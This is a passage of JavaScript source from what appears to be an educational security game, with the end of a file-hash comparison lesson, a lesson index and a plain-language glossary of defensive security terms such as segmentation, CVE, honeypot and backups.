    h('h4', {}, 'The vendor\'s published SHA-256'),
    published,
    h('h4', {}, 'Your file'),
    choose,
    area,
    h('p', { class: 'note' }, 'Try changing a single letter in the file.'),
    mine,
    verdict,
  );
}

export const MID_LESSONS = {
  networks: ['Networks', networks],
  risk: ['Risk map', risk],
  vulns: ['Vulnerabilities', vulns],
  slowscan: ['Slow scan', slowscan],
  power: ['Power & boot', power],
  callers: ['Callers', callers],
  traffic: ['Floods', traffic],
  backups: ['Backups', backups],
  hashes: ['Fingerprints', hashes],
};

/** The words this tower adds to the glossary. */
export const MID_WORDS = [
  ['Segmentation', ['segmentation', 'segment', 'flat network'], 'Splitting a network into separate streets with firewalls between, so one break-in can\'t spread everywhere.'],
  ['DMZ', ['dmz', 'public services'], 'The network for machines the internet must reach, like the web portals, kept apart from everything else.'],
  ['OT', ['ot', 'treatment works controls', 'plc', 'scada'], 'Operational technology: computers that run physical things, like pumps and valves at the water works.'],
  ['Risk register', ['risk register'], 'The list of what could go wrong, how likely, how bad, and who owns fixing it.'],
  ['Vulnerability', ['vulnerabilities', 'vulnerability', 'weakness'], 'A weakness in software or setup that an attacker could use.'],
  ['CVE', ['cve'], 'The ID number a known vulnerability gets, like CVE-2007-2447, so everybody means the same one.'],
  ['CVSS', ['cvss'], 'A 0 to 10 score for how serious a vulnerability is.'],
  ['Patch', ['patches', 'patch', 'patching'], 'An update that fixes a vulnerability.'],
  ['Honeypot', ['honeypot', 'decoy'], 'A fake machine nobody real uses. Anybody who touches it is up to something.'],
  ['Threshold', ['threshold'], 'The line an alarm counts up to before it rings.'],
  ['UPS', ['ups'], 'Uninterruptible power supply: a battery that keeps machines on when the power goes.'],
  ['BIOS', ['bios', 'uefi'], 'The board\'s own small program that starts a computer and remembers which disk to boot from.'],
  ['Social engineering', ['social engineering', 'pretext'], 'Tricking a person, not a computer: pretending to be someone to get help you shouldn\'t.'],
  ['DDoS', ['ddos', 'flood'], 'Distributed denial of service: many machines flooding a server so honest users can\'t get through.'],
  ['Botnet', ['botnet'], 'Thousands of infected computers an attacker controls together.'],
  ['Rate limit', ['rate limit'], 'A cap on how many requests one address may send a second.'],
  ['Backup', ['backups', 'backup', 'offline copy'], 'A copy of your data you can restore from. Only useful if the attacker can\'t reach it.'],
  ['RPO', ['rpo'], 'Recovery point objective: how much recent work you can afford to lose.'],
  ['RTO', ['rto'], 'Recovery time objective: the longest a system can be down before it really hurts.'],
  ['Hash', ['hash', 'checksum', 'fingerprint'], 'A file\'s fingerprint: change one byte and it changes completely.'],
];
